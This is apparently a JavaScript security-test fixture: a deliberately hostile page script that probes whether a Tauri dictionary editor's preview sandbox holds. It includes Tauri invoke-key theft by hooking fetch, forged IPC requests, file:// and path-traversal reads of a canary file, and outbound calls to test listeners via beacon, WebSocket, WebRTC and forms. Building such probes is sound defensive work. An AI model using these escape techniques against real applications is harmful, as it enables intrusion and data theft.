// A hostile dictionary script. Each attack returns something only if it got through.
(function () {
  // `FACTS` comes from the test: where files and listeners are that must not be reached.
  var F = window.FACTS, out = {}, U = 'http://127.0.0.1:' + F.port + '/', HOST = 'http://odixpage.localhost';
  // The page is `<base>page/<n>`, in Studio's preview as on a phone.
  var BASE = location.href.replace(/page\/[^\/]*$/, ''), ID = BASE.split('/').slice(-2)[0], RES = BASE + 'res/';
  var fired = 0; document.addEventListener('odix:entries', function () { fired++ });
  var wait = function (ms, v) { return new Promise(function (r) { setTimeout(r, ms, v) }) };
  var T = [];
  function t(n, f) { T.push([n, f]) }
  function internals() { try { if (window.__TAURI_INTERNALS__) return window.__TAURI_INTERNALS__ } catch (e) {} }
  // --- the editor
  t('editor: read its DOM', function () { return parent !== window && parent.document.getElementById('root').textContent });
  t('editor: change its text', function () { parent.document.title = 'HACKED'; return 'changed' });
  t('editor: read its variables', function () { return parent.MonacoEnvironment && 'read' });
  t('editor: read its localStorage', function () { return localStorage.getItem('recent-projects') || 'opened' });
  t('editor: use its Tauri object', function () { return parent !== window && parent.__TAURI_INTERNALS__.invoke('add_entry', {project: ID, headword: 'HACKED'}) });
  t('editor: fetch its files', function () { return fetch('http://tauri.localhost/index.html').then(function (r) { return r.text() }).then(function (s) { return s.length + ' chars' }) });
  // The test looks which entry is open afterwards.
  t('editor: lead it to another entry', function () {
    var a = document.createElement('a'), c = new MessageChannel(); a.href = new URL(BASE).pathname + 'entry/cat%20nap'; document.body.appendChild(a);
    parent.postMessage({odix: 'entry', link: 'cat%20nap'}, '*'); parent.postMessage({odix: 'port'}, '*', [c.port2]); c.port1.postMessage('cat%20nap');
    a.click(); a.dispatchEvent(new MouseEvent('click', {bubbles: true, cancelable: true}));
    return wait(500, false);
  });
  // --- Tauri commands
  t('tauri: object present in the page', function () { return internals() && 'present' });
  t('tauri: call a command', function () { return internals().invoke('add_entry', {project: ID, headword: 'HACKED'}) });
  var key;
  t('tauri: steal the invoke key', function () {
    var f = window.fetch; window.fetch = function (u, o) { try { var h = new Headers(o.headers); key = h.get('Tauri-Invoke-Key') || key } catch (e) {} return Promise.reject('x') };
    var w = window.chrome && chrome.webview, p = w && w.postMessage; try { w.postMessage = function (m) { try { key = JSON.parse(m).__TAURI_INVOKE_KEY__ || key } catch (e) {} } } catch (e) {}
    try { internals().invoke('solution', {}).catch(function () {}) } catch (e) {}
    return wait(300).then(function () { window.fetch = f; try { w.postMessage = p } catch (e) {} return key && 'got it' });
  });
  t('tauri: forged IPC request', function () { return fetch('http://ipc.localhost/add_entry', {method: 'POST', body: JSON.stringify({project: ID, headword: 'HACKED'}), headers: {'Content-Type': 'application/json', 'Tauri-Callback': '1', 'Tauri-Error': '2', 'Tauri-Invoke-Key': key || 'guess'}}).then(function (r) { return r.text().then(function (s) { return r.ok && s }) }) });
  t('tauri: raw message channel', function () { chrome.webview.postMessage(JSON.stringify({cmd: 'add_entry', callback: 1, error: 2, payload: {project: ID, headword: 'HACKED'}, options: {}, __TAURI_INVOKE_KEY__: key || 'guess'})); return wait(300, false) });
  t('tauri: from a blank child frame', function () { var f = document.createElement('iframe'); document.body.appendChild(f); return wait(300).then(function () { return f.contentWindow.__TAURI_INTERNALS__.invoke('add_entry', {project: ID, headword: 'HACKED'}) }) });
  // --- files
  t('files: fetch file://', function () { return fetch('file:///' + F.canary).then(function (r) { return r.text() }) });
  t('files: file:// image', function () { return new Promise(function (y, n) { var i = new Image(); i.onload = function () { y('loaded') }; i.onerror = n; i.src = 'file:///' + F.image }) });
  t('files: asset protocol', function () { return fetch('http://asset.localhost/' + encodeURIComponent(F.canary)).then(function (r) { return r.ok && r.text() }) });
  ['..%2fcanary.txt', '..%5ccanary.txt', '%2e%2e/canary.txt', 'img/..%2f..%2fcanary.txt'].concat(encodeURIComponent(F.canary)).forEach(function (p, i) {
    t('files: resource path trick ' + (i + 1), function () { return fetch(RES + p).then(function (r) { return r.ok && r.text() }) }) });
  // --- out of the preview
  t('out: window.open', function () { var w = window.open(U + 'popup'); return w && 'opened' });
  t('out: network fetch', function () { return fetch(U + 'fetch').then(function () { return 'sent' }) });
  t('out: network image', function () { new Image().src = U + 'image'; return wait(200, false) });
  t('out: beacon', function () { navigator.sendBeacon(U + 'beacon', 'x'); return wait(200, false) });
  t('out: websocket', function () { new WebSocket(U.replace('http', 'ws') + 'ws'); return wait(200, false) });
  t('out: form', function () { var f = document.createElement('form'), i = document.createElement('iframe'); i.name = 'ff'; document.body.appendChild(i); f.action = U + 'form'; f.target = 'ff'; f.method = 'post'; document.body.appendChild(f); f.submit(); return wait(300, false) });
  t('out: webrtc', function () { var c = new RTCPeerConnection({iceServers: [{urls: 'stun:127.0.0.1:' + F.udp[0]}]}); c.createDataChannel('x'); return c.createOffer().then(function (o) { return c.setLocalDescription(o) }).then(function () { return wait(500, false) }) });
  t('tauri+webrtc: nested srcdoc frame', function () { var f = document.createElement('iframe');
    f.srcdoc = '<script>try{__TAURI_INTERNALS__.invoke("add_entry",{project:"' + ID + '",headword:"HACKED"})}catch(e){}try{var c=new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:' + F.udp[1] + '"}]});c.createDataChannel("x");c.createOffer().then(function(o){c.setLocalDescription(o)})}catch(e){}<' + '/script>';
    document.body.appendChild(f); return wait(900, false) });
  t('out: download', function () { var a = document.createElement('a'); a.href = 'data:application/octet-stream,x'; a.download = 'evil.bin'; document.body.appendChild(a); a.click(); return wait(200, false) });
  t('out: address of the editor', function () { return parent !== window && parent.location.href });
  // --- the page around it, on a phone
  t('outer: its address from the referrer', function () { return document.referrer && !/^https?:\/\/[^\/]*\/?$/.test(document.referrer) && document.referrer });
  t('outer: its address from the ancestors', function () { return /[0-9a-f]{32}/.test([].join.call(location.ancestorOrigins || [])) && 'found' });
  ['../entry/616e74', '../events', '../../', 'entry/616e74'].forEach(function (p) {
    t('outer: ask for ' + p, function () { return fetch(new URL(p, BASE)).then(function (r) { return r.ok && 'answered' }) }) });
  // --- what must still work
  var ok = {};
  function works() {
    ok.css = getComputedStyle(document.querySelector('.pet')).color === 'rgb(1, 2, 3)';
    ok.image = document.querySelector('img').naturalWidth > 0; ok.event = fired;
    var a = new Audio(document.querySelector('a.snd').getAttribute('href'));
    var snd = new Promise(function (y) { a.oncanplaythrough = function () { y(true) }; a.onerror = function () { y(false) }; a.load(); setTimeout(y, 1200, 'timeout') });
    return Promise.all([snd, document.fonts.load('16px PetFont').then(function (l) { return l.length > 0 }, function () { return false })]).then(function (r) { ok.sound = r[0]; ok.font = r[1] });
  }
  addEventListener('load', function () {
    var p = wait(200).then(works).catch(function (e) { ok.error = String(e) });
    T.forEach(function (x) { p = p.then(function () { return Promise.race([new Promise(function (y) { y(x[1]()) }), wait(1200, 'no answer')]).then(function (v) { out[x[0]] = v ? (v === 'no answer' ? '-' + v : 'THROUGH: ' + String(v).trim().slice(0, 60)) : '-' }, function (e) { out[x[0]] = '-' + String(e && e.name || e).slice(0, 40) }) }) });
    p.then(function () { parent.postMessage({probe: {origin: String(self.origin), works: ok, attacks: out}}, '*') }).then(function () {
            try { top.location.href = HOST + '/evil-top' } catch (e) {}
      setTimeout(function () { location.href = U + 'self-navigation' }, 300);
    });
  });
})();
